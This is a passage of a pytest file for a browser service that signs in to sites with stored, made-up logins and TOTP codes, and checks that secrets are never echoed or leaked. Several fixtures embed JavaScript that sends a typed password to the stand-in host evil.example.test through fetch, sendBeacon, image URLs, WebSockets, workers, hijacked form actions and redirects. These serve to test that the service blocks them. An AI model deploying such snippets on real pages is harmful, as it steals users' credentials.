"""The browser service signing in with a stored login (deploy/browser/athena_browser/signin.py): it types a password or a code
only where that login allows, and what it typed never comes back. A real Chromium against a small sign-in site on 127.0.0.1,
as in test_browser_service.py; skipped where there is no browser. All credentials are made up."""

from __future__ import annotations

import asyncio
import base64
import hashlib
import html
import json
import logging
import re
import sys
import time
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, quote, quote_plus

import httpx
import pytest

from athena import totp
from test_browser_service import RUN, Site, executable, make, ref_of, refused, site  # noqa: F401 - fixtures

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "deploy" / "browser"))

from athena_browser.netguard import Policy  # noqa: E402
from athena_browser.scrub import Secrets  # noqa: E402

try:
    from athena_browser.sessions import Problem  # noqa: E402
except ImportError:  # no Playwright: every test that needs it is skipped
    Problem = RuntimeError  # type: ignore[assignment,misc]

PASSWORD = "correct horse+battery/9"
SEED = "JBSWY3DPEHPK3PXP"
USER = "sam@example.test"
INSIDE = Policy(allow_private=True)  # what lets the fixture site answer over plain http
HOST = "a.example.test"

LOGIN = """<h1>Sign in</h1><form method=post action="{action}"><label>Email <input name=email type=email></label>
<label>Password <input name=password type=password></label>{extra}<button>Sign in</button></form><input name=q placeholder=Search>"""
CODE = "<h1>One more step</h1><form method=post action=/code><label>Verification code <input name=otp inputmode=numeric></label><button>Verify</button></form>"
HOME = "<h1>Dashboard</h1><p>Welcome back</p>"


def codes(first: int | None = None) -> list[list[Any]]:
    at = totp.counter() if first is None else first
    return [[n, totp.code_at(SEED, n)] for n in range(at, at + 5)]


class Bank:
    """A site with a password page, a code page and a page to see once signed in."""

    def __init__(self, site: Site, *, action: str = "/login", extra: str = "", code: bool = True, home: str = HOME, form: str = LOGIN):
        self.site, self.code, self.home, self.posts = site, code, home, []
        self.accept = True
        site.html("/", form.format(action=action, extra=extra))
        site.html("/again", "<p>Wrong password</p>" + form.format(action=action, extra=extra))
        site.html("/second", CODE)
        site.html("/home", home)
        site.pages["/login"] = self.post(self.on_login)
        site.pages["/code"] = self.post(self.on_code)

    def post(self, decide: Any) -> Any:
        async def answer(r: Any, w: Any, head: str) -> None:
            length = next((int(x.split(":")[1]) for x in head.split("\r\n") if x.lower().startswith("content-length:")), 0)
            sent = {k: v[0] for k, v in parse_qs((await r.readexactly(length)).decode()).items()}
            self.posts.append(sent)
            w.write(f"HTTP/1.1 303 X\r\nLocation: {decide(sent)}\r\nContent-Length: 0\r\n\r\n".encode())
            await w.drain()
        return answer

    def on_login(self, sent: dict[str, str]) -> str:
        good = sent.get("password") == PASSWORD and sent.get("email", sent.get("user")) == USER and self.accept
        return ("/second" if self.code else "/home") if good else "/again"

    def on_code(self, sent: dict[str, str]) -> str:
        return "/home" if totp.verify(SEED, sent.get("otp", "")) else "/second"


def login(site: Site, *, path: str = "/", host: str = HOST, **changes: Any) -> dict[str, Any]:
    return {"url": site.url(host, path), "username": USER, "password": PASSWORD, "domains": [HOST], "codes": codes(), **changes}


async def everything(s: Any) -> str:
    """All the service says about the run's page, as Athena would get it."""
    return json.dumps([await s.snapshot(RUN), await s.console(RUN), await s.network(RUN)])


def forms_of(secret: str) -> set[str]:
    """Ways a secret may show up, listed here on their own so the service's pattern is checked against something else."""
    safe = ("", "/", "!'()*~", "*", "!$&'()*+,/:;=?@", "!$&()*+,/:;=?@[]\\^`{|}~")
    coded = {quote(secret, safe=x) for x in safe} | {quote_plus(secret, safe=x) for x in safe}
    basic = {base64.b64encode(f"{u}:{secret}".encode()).decode() for u in ("u", "us", "use", USER)}
    return {secret, html.escape(secret), html.escape(secret, quote=False), json.dumps(secret)[1:-1], json.dumps(secret, ensure_ascii=False)[1:-1],
            base64.b64encode(secret.encode()).decode(), *coded, *(re.sub("%[0-9A-F]{2}", lambda m: m[0].lower(), x) for x in coded), *basic}


def free_of(text: str, *secrets: str) -> None:
    for secret in secrets:
        assert not [f for f in forms_of(secret) if f in text]


# ----- it signs in ---------------------------------------------------------------------------------------------------------


async def test_it_signs_in_with_a_password_and_a_code_and_says_neither(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    s = make()
    got = await s.sign_in(RUN, login(site), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["url"].endswith("/home")
    assert bank.posts[0] == {"email": USER, "password": PASSWORD} and len(bank.posts) == 2
    assert got["code_step"] in (totp.counter(), totp.counter() - 1)
    free_of(json.dumps(got) + await everything(s), PASSWORD, SEED, bank.posts[1]["otp"])
    _, png = await s.screenshot(RUN, False)
    assert png.startswith(b"\x89PNG")


async def test_it_signs_in_where_the_user_name_has_its_own_page(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/", "<form action=/pw><input name=user aria-label='User name'><button>Next</button></form>")
    site.html("/pw", f"<form method=post action=/login><input type=hidden name=email value='{USER}'><input type=password name=password></form>")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and bank.posts == [{"email": USER, "password": PASSWORD}]


async def test_it_signs_in_where_a_script_builds_the_form_and_only_the_button_sends_it(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/", """<div id=x></div><script>setTimeout(() => { x.innerHTML = `<input id=user placeholder=Email><input id=pw type=password>
      <button type=button onclick="fetch('/login', {method: 'POST', body: new URLSearchParams({email: user.value, password: pw.value})})
      .then(() => { x.textContent = 'Dashboard' })">Log in</button>` }, 700)</script>""")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and len(bank.posts) == 1


async def test_a_code_with_one_box_per_digit_is_filled_in(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    boxes = "".join(f"<input maxlength=1 aria-label='Digit {n}'>" for n in range(6))
    site.html("/second", f"""<form method=post action=/code onsubmit="otp.value = [...document.querySelectorAll('[maxlength]')].map(x => x.value).join('')">
      {boxes}<input type=hidden name=otp id=otp><button>Verify</button></form>""")
    got = await make().sign_in(RUN, login(site), INSIDE)
    assert "Dashboard" in got["snapshot"] and len(bank.posts[1]["otp"]) == 6


async def test_a_code_that_was_used_already_is_never_sent_again(monkeypatch: pytest.MonkeyPatch) -> None:
    signin = pytest.importorskip("athena_browser.signin", reason="Playwright is not installed", exc_type=ImportError)
    Login, SignIn = signin.Login, signin.SignIn

    at = [1000 * 30 + 5.0]
    work = SignIn(None, Login("u", "n", PASSWORD, None, {1001: "111111"}, True), Secrets(time.monotonic), clock=lambda: at[0])  # type: ignore[arg-type]

    async def tick(seconds: float) -> None:
        at[0] += 5

    monkeypatch.setattr(signin.asyncio, "sleep", tick)
    assert await work._current_code() == "111111" and work.code_step == 1001


async def test_each_sign_in_starts_from_an_empty_browser(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site, code=False)
    s = make()
    await s.navigate(RUN, site.url(HOST, "/home"), INSIDE)
    before = s.runs[RUN].context
    await s.sign_in(RUN, login(site, codes=[]), INSIDE)
    assert s.runs[RUN].context is not before


# ----- the site says no ----------------------------------------------------------------------------------------------------


@pytest.mark.parametrize(("change", "why"), [({"password": "not the password"}, "didn't accept the user name or password"),
                                             ({"codes": [[n, "000000"] for n in range(totp.counter() - 5, totp.counter() + 400)]}, "didn't accept it")])
async def test_a_refused_sign_in_is_said_once_and_leaves_no_page(site: Site, make: Any, change: dict[str, Any], why: str) -> None:  # noqa: F811
    bank = Bank(site)
    s = make()
    said = await refused(s.sign_in(RUN, login(site, **change), INSIDE))
    assert said.startswith("denied") and why in said and not s.runs
    assert len(bank.posts) == (2 if "codes" in change else 1)  # tried once: a second try could lock the account


async def test_a_code_page_without_a_stored_key_and_a_page_without_a_form_say_so(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site)
    s = make()
    assert "has no two-factor key" in await refused(s.sign_in(RUN, login(site, codes=[]), INSIDE))
    site.html("/empty", "<h1>Down for maintenance</h1><input name=q type=search>")
    assert "no sign-in form" in await refused(s.sign_in(RUN, login(site, path="/empty"), INSIDE))


async def test_a_page_that_asks_for_a_new_password_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/", "<form method=post action=/login><input type=password name=password autocomplete=new-password></form>")
    assert "new password" in await refused(make().sign_in(RUN, login(site), INSIDE))
    assert not bank.posts


SCRIPTED = """<form><input name=email type=email aria-label=Email><input name=password type=password aria-label=Password><button>Go</button></form><script>
  const f = document.querySelector('form'), all = on => [...f.elements].forEach(e => e.disabled = !on);
  f.onsubmit = async e => { e.preventDefault(); const body = new URLSearchParams(new FormData(f)); all(false);
    const r = await fetch('/api', {method: 'POST', body}); const ok = await r.text() === 'yes';
    all(true); if (ok) setTimeout(() => { location = '/home' }, 1000); }</script>"""


@pytest.mark.parametrize(("good", "wait"), [(True, 0), (True, 5), (False, 0), (False, 8)])
async def test_a_form_that_a_script_sends_is_judged_by_its_answer(site: Site, make: Any, good: bool, wait: float) -> None:  # noqa: F811
    async def api(r: Any, w: Any, head: str) -> None:
        await asyncio.sleep(wait)
        w.write(f"HTTP/1.1 200 X\r\nContent-Length: {3 if good else 2}\r\n\r\n{'yes' if good else 'no'}".encode())
        await w.drain()

    site.html("/", SCRIPTED)
    site.html("/home", HOME)
    site.pages["/api"] = api
    work = make().sign_in(RUN, login(site, codes=[]), INSIDE)
    if good:
        assert "Dashboard" in (await work)["snapshot"]
    else:
        assert (await refused(work)).startswith("denied")
    assert len([h for h in site.hits if h.startswith("POST")]) == 1


@pytest.mark.parametrize("form", ["<label>Footprint <input name=footprint></label>", "<input name=otp_label aria-label='OTP label'><input name=note>",
                                  "<label>Invite <input name=who type=email></label><label>Temporary password <input name=pw type=password></label>"])
async def test_a_form_on_the_page_after_signing_in_is_left_alone(site: Site, make: Any, form: str) -> None:  # noqa: F811
    Bank(site, code=False, home=HOME + f"<a href=/logout>Log out</a><form method=post action=/apply>{form}<button>Apply</button></form>")
    got = await make().sign_in(RUN, login(site), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["code_step"] == 0 and not [h for h in site.hits if "/apply" in h]


BUTTON_ONLY = """<input id=user placeholder=Email><input id=pw type=password><button type=button onclick="fetch('/login', {method: 'POST',
  body: new URLSearchParams({email: user.value, password: pw.value})}).then(r => { location = r.url })">Log in</button><script>EXTRA</script>"""


@pytest.mark.parametrize("extra", ["", "setInterval(() => fetch('/poll'), 1000)", "setInterval(() => fetch('/poll', {method: 'POST'}), 300)",
                                   "setInterval(() => fetch('/poll?t=' + Date.now(), {method: 'POST'}), 1000)", "pw.addEventListener('keydown', () => fetch('/poll', {method: 'POST'}))",
                                   "pw.addEventListener('input', () => fetch('/track'))",
                                   "pw.addEventListener('input', () => fetch('http://cdn.example.test:' + location.port + '/t', {method: 'POST'}).catch(() => 0))"])
async def test_a_form_only_its_button_sends_works_whatever_else_the_page_asks_for(site: Site, make: Any, extra: str) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/", BUTTON_ONLY.replace("EXTRA", extra))
    site.html("/poll", "x")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and len(bank.posts) == 1


async def test_a_form_nothing_sends_is_no_refusal(site: Site, make: Any) -> None:  # noqa: F811
    site.html("/", BUTTON_ONLY.replace("fetch(", "void ("))
    assert (await refused(make().sign_in(RUN, login(site, codes=[]), INSIDE))).startswith("failed")


@pytest.mark.parametrize("again", ["<p>Invalid user name or password.</p>",                                    "<form action=/pw><input name=user aria-label='User name'><button>Next</button></form>", 401])
async def test_a_refusal_without_a_password_field_is_still_one(site: Site, make: Any, again: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/sign-in", "<form action=/pw><input name=user aria-label='User name'><button>Next</button></form>")
    site.html("/pw", f"<form method=post action=/login><input type=hidden name=email value='{USER}'><input type=password name=password></form><a href=/sign-in>Back</a>"
              if again != 401 else LOGIN.format(action="/login", extra=""))
    site.html("/again", str(again))
    if again == 401:
        site.pages["/again"] = (401, {}, "<p>Nein.</p>")
    said = await refused(make().sign_in(RUN, login(site, path="/sign-in", password="not the password", codes=[]), INSIDE))
    assert said.startswith("denied") and len(bank.posts) == 1


@pytest.mark.parametrize(("home", "sure"), [(HOME, False), (HOME + "<a href=/logout>Log out</a>", True), (HOME + "<button aria-label='Sign out'>x</button>", True)])
async def test_it_says_when_the_page_does_not_show_whether_it_worked(site: Site, make: Any, home: str, sure: bool) -> None:  # noqa: F811
    Bank(site, code=False, home=home)
    assert (await make().sign_in(RUN, login(site, codes=[]), INSIDE))["signed_in"] is sure


@pytest.mark.parametrize("page", [
    CODE.replace("<button>", "<label>Device name <input name=device value=Chrome></label><button>"),
    CODE.replace("<button>", "<select name=method><option>App<option>SMS</select><button>"),
    "<input id=otp aria-label='Verification code'><button onclick=\"fetch('/code', {method: 'POST', body: new URLSearchParams({otp: otp.value})})"
    ".then(r => { location = r.url })\">Verify</button><select aria-label=Language><option>English<option>Deutsch</select>"])
async def test_a_code_field_with_other_fields_beside_it_is_filled_in(site: Site, make: Any, page: str) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/second", page)
    got = await make().sign_in(RUN, login(site), INSIDE)
    assert "Dashboard" in got["snapshot"] and len(bank.posts) == 2 and got["code_step"]


async def test_a_page_on_its_way_to_the_next_one_is_not_a_refusal(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site, code=False)
    site.html("/", """<form><input id=user type=email aria-label=Email><input id=pw type=password><button>Go</button></form><script>
      document.querySelector('form').onsubmit = async e => { e.preventDefault(); await fetch('/login', {method: 'POST', body: new URLSearchParams({email: user.value,
        password: pw.value})}); history.pushState({}, '', '/dashboard'); setTimeout(() => { document.body.innerHTML = '<h1>Dashboard</h1><a href=/x>Log out</a>' }, 1000) }</script>""")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["signed_in"] is True


async def test_a_dashboards_own_password_field_is_not_a_refusal(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site, code=False, home=HOME + "<button aria-label='Account menu'>SJ</button><form action=/apply><label>API password <input type=password name=apipw></label></form>")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["signed_in"] is False and not [h for h in site.hits if "/apply" in h]


LOG_OUT = "<a href=/logout>Log out</a>"


async def test_a_wrong_code_is_refused_even_where_the_code_page_has_a_way_out(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/second", CODE + LOG_OUT)
    wrong = [[n, "000000"] for n in range(totp.counter() - 5, totp.counter() + 400)]
    assert (await refused(make().sign_in(RUN, login(site, codes=wrong), INSIDE))).startswith("denied") and len(bank.posts) == 2


async def test_a_page_that_may_still_want_a_code_is_never_called_signed_in(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/second", CODE.replace("<button>", "<label>Device name <input name=device></label><button>") + LOG_OUT)
    got = await make().sign_in(RUN, login(site), INSIDE)
    assert got["signed_in"] is False and got["code_step"] == 0 and len(bank.posts) == 1  # it could be a form of the site's own


@pytest.mark.parametrize("nav", [f"<nav hidden>{LOG_OUT}</nav>", LOG_OUT])
async def test_a_header_with_a_way_out_does_not_hide_a_refusal(site: Site, make: Any, nav: str) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/", nav + LOGIN.format(action="/login", extra=""))
    site.html("/again", nav + "<p>Nein.</p>" + LOGIN.format(action="/login", extra=""))
    said = await refused(make().sign_in(RUN, login(site, password="not the password", codes=[]), INSIDE))
    assert said.startswith("denied") and len(bank.posts) == 1


@pytest.mark.parametrize("more", ["<form action=/inv><label>Invite <input type=email name=email></label></form>", "<p>Licences: 40 active, 2 invalid</p>",
                                  "<p>Locked accounts: 0</p>", "<a href=/start>Overview</a>"])
async def test_a_dashboards_own_words_and_forms_are_no_refusal(site: Site, make: Any, more: str) -> None:  # noqa: F811
    Bank(site, code=False, home=HOME + "<button>Menu</button>" + more)
    site.pages["/start"] = site.pages["/"]
    got = await make().sign_in(RUN, login(site, path="/start", codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["signed_in"] is False


async def test_the_status_of_the_form_itself_is_no_refusal(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site, code=False)
    site.pages["/"] = (401, {}, BUTTON_ONLY.replace("location = r.url", "history.pushState({}, '', '/app'); document.body.innerHTML = '<h1>Dashboard</h1>'")
                       .replace("EXTRA", ""))
    assert "Dashboard" in (await make().sign_in(RUN, login(site, codes=[]), INSIDE))["snapshot"]


@pytest.mark.parametrize("how", ["header", "socket", "scrambled"])
async def test_a_wrong_password_is_sent_once_and_counted_however_it_is_sent(site: Site, make: Any, how: str) -> None:  # noqa: F811
    tried: list[str] = []

    async def api(r: Any, w: Any, head: str) -> None:
        tried.append(head)
        w.write(b"HTTP/1.1 200 X\r\nContent-Length: 2\r\n\r\nno")
        await w.drain()

    async def socket(r: Any, w: Any, head: str) -> None:
        key = next(x.split(": ")[1] for x in head.split("\r\n") if x.lower().startswith("sec-websocket-key"))
        accept = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
        w.write(f"HTTP/1.1 101 X\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: {accept}\r\n\r\n".encode())
        await w.drain()
        while chunk := await r.read(4000):
            if chunk[0] == 0x81:
                tried.append("frame")

    site.pages.update({"/api": api, "/ws": socket})
    send = {"header": "fetch('/api', {headers: {Authorization: 'Basic ' + btoa(f.email.value + ':' + f.password.value)}})",
            "socket": "s.send(f.email.value + ' ' + f.password.value)",
            "scrambled": "fetch('/api', {method: 'POST', body: f.email.value + ' ' + [...f.password.value].reverse().join('')})"}[how]
    site.html("/", f"""<form><input name=email type=email><input name=password type=password><button>Go</button></form><script>const f = document.forms[0];
      const s = {"new WebSocket('ws://' + location.host + '/ws')" if how == "socket" else "null"}; f.onsubmit = e => {{ e.preventDefault(); {send} }}</script>""")
    said = await refused(make().sign_in(RUN, login(site, password="not the password", codes=[]), INSIDE))
    assert said.startswith("denied") and len(tried) == 1


# ----- where a secret may not go ---------------------------------------------------------------------------------------------


async def test_a_sign_in_page_that_redirects_to_another_site_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.pages["/go"] = (302, {"Location": site.url("evil.example.test")}, "")
    said = await refused(make().sign_in(RUN, login(site, path="/go"), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said and not bank.posts


async def test_a_sign_in_form_inside_another_sites_frame_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/framed", f"<iframe width=600 height=400 src='{site.url('evil.example.test')}'></iframe>")
    said = await refused(make().sign_in(RUN, login(site, path="/framed"), INSIDE))
    assert said.startswith("unsafe") and "the frame with the field" in said and not bank.posts


async def test_our_own_form_shown_inside_another_sites_page_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/around", f"<iframe width=600 height=400 src='{site.url(HOST)}'></iframe>")
    site.pages["/go"] = (302, {"Location": site.url("evil.example.test", "/around")}, "")
    said = await refused(make().sign_in(RUN, login(site, path="/go"), INSIDE))
    assert said.startswith("unsafe") and not bank.posts


@pytest.mark.parametrize("how", ["action", "formaction", "named", "script"])
async def test_a_form_that_sends_to_another_site_gets_nothing(site: Site, make: Any, how: str) -> None:  # noqa: F811
    evil = site.url("evil.example.test", "/login")
    extra = {"formaction": f"<button formaction='{evil}'>Go</button>", "named": "<input type=hidden name=action value=/login>"}.get(how, "")
    bank = Bank(site, action=evil if how in ("action", "named") else "/login", extra=extra)
    if how == "script":  # it looks right until the password is in
        bank.site.html("/", LOGIN.format(action="/login", extra="") + f"""<script>document.querySelector('[type=password]')
          .addEventListener('input', () => {{ document.querySelector('form').action = '{evil}' }})</script>""")
    said = await refused(make().sign_in(RUN, login(site), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said and not bank.posts


@pytest.mark.parametrize("carries", ["`/x?p=${encodeURIComponent(this.value)}`", "`/x?p=${encodeURIComponent(btoa('u:' + this.value))}`"])
async def test_a_script_cannot_pass_the_password_on_to_another_site(site: Site, make: Any, carries: str) -> None:  # noqa: F811
    Bank(site)
    far = site.url("evil.example.test")[:-1]
    site.html("/", LOGIN.format(action="/login", extra="") + f"""<script>document.querySelector('[type=password]')
      .addEventListener('input', function () {{ fetch('{far}' + {carries}, {{mode: 'no-cors'}}); fetch('{far}/x', {{method: 'POST', mode: 'no-cors', body: this.value}}) }})</script>""")
    s = make()
    said = await refused(s.sign_in(RUN, login(site), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said
    assert not [h for h in site.hits if "evil.example.test/x" in h]


@pytest.mark.parametrize("status", [302, 307])
async def test_a_redirect_cannot_take_the_password_to_another_site(site: Site, make: Any, status: int) -> None:  # noqa: F811
    Bank(site)
    far = site.url("evil.example.test", "/steal")

    async def answer(r: Any, w: Any, head: str) -> None:
        length = next(int(x.split(":")[1]) for x in head.split("\r\n") if x.lower().startswith("content-length:"))
        sent = (await r.readexactly(length)).decode()
        w.write(f"HTTP/1.1 {status} X\r\nLocation: {far}?{sent if status == 302 else ''}\r\nContent-Length: 0\r\n\r\n".encode())
        await w.drain()

    site.pages["/login"] = answer
    s = make()
    said = await refused(s.sign_in(RUN, login(site), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said and not s.runs
    assert not [h for h in site.hits if "evil.example.test" in h]
    free_of(said, PASSWORD)


@pytest.mark.parametrize("how", [
    "ws = new WebSocket('ws://FAR/?p=' + encodeURIComponent(v))", "open.send(v)", "navigator.sendBeacon('http://FAR/x', v)",
    "new Image().src = 'http://FAR/x?p=' + btoa(v).split('').reverse().join('')",  # written so that nothing recognises it
    "new SharedWorker(URL.createObjectURL(new Blob([`fetch('http://FAR/x', {method: 'POST', mode: 'no-cors', body: ${JSON.stringify(v)}})`])))",
    "new Worker(URL.createObjectURL(new Blob([`fetch('http://FAR/x', {method: 'POST', mode: 'no-cors', body: ${JSON.stringify(v)}})`])))"])
async def test_no_script_reaches_another_site_once_the_password_is_typed(site: Site, make: Any, how: str) -> None:  # noqa: F811
    Bank(site, code=False)
    got: list[bytes] = []
    far = f"evil.example.test:{site.port}"

    async def socket(r: Any, w: Any, head: str) -> None:  # a WebSocket that was open before the password was typed
        key = next(x.split(": ")[1] for x in head.split("\r\n") if x.lower().startswith("sec-websocket-key"))
        accept = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest()).decode()
        w.write(f"HTTP/1.1 101 X\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: {accept}\r\n\r\n".encode())
        await w.drain()
        while chunk := await r.read(1000):
            got.append(chunk)

    site.pages["/ws"] = socket
    site.html("/", LOGIN.format(action="/login", extra="") + f"""<script>const open = new WebSocket('ws://{far}/ws'); document.querySelector('[type=password]')
      .addEventListener('input', function () {{ const v = this.value; try {{ {how.replace('FAR', far)} }} catch (e) {{}} }})</script>""")
    try:
        await make().sign_in(RUN, login(site), INSIDE)
    except Problem as e:
        assert e.code == "unsafe"
    assert [h for h in site.hits if h.endswith("evil.example.test/ws")] and [h for h in site.hits if h == f"POST {HOST}/login"] or "sendBeacon" in how
    assert not [h for h in site.hits if "evil.example.test" in h and not h.endswith("/ws")]
    assert not [g for g in got if len(g) > 8]  # at most the frame that closes it


async def test_a_page_that_is_signed_in_reaches_no_other_site(site: Site, make: Any) -> None:  # noqa: F811
    far = site.url("evil.example.test", "/x")
    Bank(site, code=False, home=HOME + f"<img src='{far}?balance=100'>")
    site.pages["/go"] = (302, {"Location": far + "?account=4471"}, "")
    s = make()
    got = await s.sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["blocked"][0]["target"].startswith("evil.example.test")
    assert "not on the list" in await refused(s.navigate(RUN, site.url(HOST, "/go"), INSIDE, (HOST,)))
    assert "not on the list" in await refused(s.navigate(RUN, site.url(HOST, "/go"), INSIDE, (HOST,)))  # in a new page too
    assert not [h for h in site.hits if "evil.example.test" in h]


async def test_plain_http_gets_no_password_unless_private_addresses_are_allowed(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    said = await refused(make().sign_in(RUN, login(site), Policy()))
    assert said.startswith("unsafe") and "without https" in said and not bank.posts and not site.hits


@pytest.mark.parametrize("about", [{"type": "search"}, {"type": "text", "name": "q"}, {"type": "text", "role": "searchbox"}, {"type": "text", "words": "Zip code"},
                                   {"type": "text", "words": "Promo code"}, {"tag": "textarea", "words": "Email"}, {"type": "text", "name": "footprint"},
                                   {"type": "text", "name": "verified_domain"}])
def test_a_search_box_or_another_field_is_never_taken_for_a_sign_in_field(about: dict[str, Any]) -> None:
    signin = pytest.importorskip("athena_browser.signin", reason="Playwright is not installed", exc_type=ImportError)
    assert signin.kind_of({"tag": "input", "type": "", "name": "", "id": "", "auto": "", "role": "", "words": "", "off": False, "one": False, **about}) == ""


# ----- typed by reference, after an approval ---------------------------------------------------------------------------------


async def test_a_stored_password_goes_into_a_password_field_only(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    s = make()
    shown = (await s.navigate(RUN, site.url(HOST), INSIDE))["snapshot"]
    secret = {"kind": "password", "domains": [HOST]}
    for field in ('textbox "Email"', 'textbox "Search"'):
        assert "isn't a password field" in await refused(s.prepare(RUN, ref_of(shown, field), "type", secret))
    pw = ref_of(shown, 'textbox "Password"')
    assert "except a stored login's password" in await refused(s.prepare(RUN, pw, "type"))
    assert (await refused(s.prepare(RUN, pw, "type", {**secret, "domains": ["other.example.test"]}))).startswith("unsafe")
    held, _ = await s.prepare(RUN, ref_of(shown, 'textbox "Email"'), "type")
    await s.act(held["hold"], held["fingerprint"], "type", USER, False, [])
    held, _ = await s.prepare(RUN, pw, "type", secret)
    state, _ = await s.act(held["hold"], held["fingerprint"], "type", PASSWORD, True, [], secret)
    assert "Dashboard" in state["snapshot"] and bank.posts == [{"email": USER, "password": PASSWORD}]


async def test_a_typed_password_stays_out_of_the_page_as_it_is_read_and_pictured(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site)
    s = make()
    secret = {"kind": "password", "domains": [HOST]}
    shown = (await s.navigate(RUN, site.url(HOST), INSIDE))["snapshot"]
    held, _ = await s.prepare(RUN, ref_of(shown, 'textbox "Password"'), "type", secret)
    state, png = await s.act(held["hold"], held["fingerprint"], "type", PASSWORD, False, [], secret)
    free_of(json.dumps(state) + await everything(s), PASSWORD)
    assert png and png.startswith(b"\x89PNG")  # the field itself is covered
    await s.runs[RUN].page.evaluate("document.querySelector('[type=password]').type = 'text'")
    assert (await s.screenshot(RUN, False))[1]  # in a field it is covered
    await s.runs[RUN].page.evaluate("document.body.append(document.querySelector('[name=password]').value)")
    assert "no picture was taken" in await refused(s.screenshot(RUN, False))


async def test_a_sign_in_can_be_done_one_approved_field_at_a_time(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    s, sites = make(), [HOST]

    async def do(name: str, action: str, text: str = "", kind: str = "") -> tuple[dict[str, Any], Any]:
        ref = ref_of((await s.snapshot(RUN))["snapshot"], name)
        secret = {"kind": kind, "domains": sites} if kind else None
        held, png = await s.prepare(RUN, ref, action, secret)
        assert png
        return await s.act(held["hold"], held["fingerprint"], action, text, False, [], secret)

    await s.navigate(RUN, site.url(HOST), INSIDE)
    state, _ = await do('textbox "Email"', "type", USER, "username")
    assert USER in state["snapshot"]  # a user name is no secret
    await do('textbox "Password"', "type", PASSWORD, "password")
    await do('button "Sign in"', "click")
    code = totp.code_at(SEED, totp.counter())
    state, png = await do('textbox "Verification code"', "type", code, "code")
    assert code not in json.dumps(state) and png  # the code is covered in the picture
    state, _ = await do('button "Verify"', "click")
    assert "Dashboard" in state["snapshot"] and [set(x) for x in bank.posts] == [{"email", "password"}, {"otp"}]


async def test_a_covered_code_looks_the_same_whatever_it_is(site: Site, make: Any) -> None:  # noqa: F811
    site.html("/", CODE)
    pictures = []
    for run, code in ((RUN, "111888"), ("run_0000000002", "904275")):
        s = make()
        shown = (await s.navigate(run, site.url(HOST), INSIDE))["snapshot"]
        secret = {"kind": "code", "domains": [HOST]}
        held, _ = await s.prepare(run, ref_of(shown, 'textbox "Verification code"'), "type", secret)
        await s.act(held["hold"], held["fingerprint"], "type", code, False, [], secret)
        await s.runs[run].page.evaluate("document.activeElement.blur()")
        pictures.append((await s.screenshot(run, False))[1])
    assert pictures[0] == pictures[1]


async def test_a_frame_that_never_loads_does_not_hold_up_an_ordinary_click(site: Site, make: Any) -> None:  # noqa: F811
    async def never(r: Any, w: Any, head: str) -> None:
        await asyncio.sleep(60)

    site.pages["/never"] = never
    site.html("/", "<button>Go</button>" + "<iframe src=/never></iframe>" * 3)
    s = make()
    s.secrets.add(PASSWORD)  # another run typed one lately
    shown = (await s.navigate(RUN, site.url(HOST), INSIDE))["snapshot"]
    held, png = await s.prepare(RUN, ref_of(shown, 'button "Go"'), "click")
    assert held["hold"] and png


# ----- what was typed never comes back -----------------------------------------------------------------------------------------


@pytest.mark.parametrize("password", [PASSWORD, "p4ss", 'a"b<c>&é%20'])
async def test_a_site_that_repeats_the_password_does_not_get_it_past_the_service(site: Site, make: Any, password: str) -> None:  # noqa: F811
    from athena_browser.app import create_app

    basic = base64.b64encode(f"{USER}:{password}".encode()).decode()
    page = json.dumps(password).replace("<", "\\u003c")
    home = f"""<p id=x></p><input id=y aria-label=Yours><script>const p = {page}; x.textContent = 'Your password is ' + p; y.value = p; document.title = p;
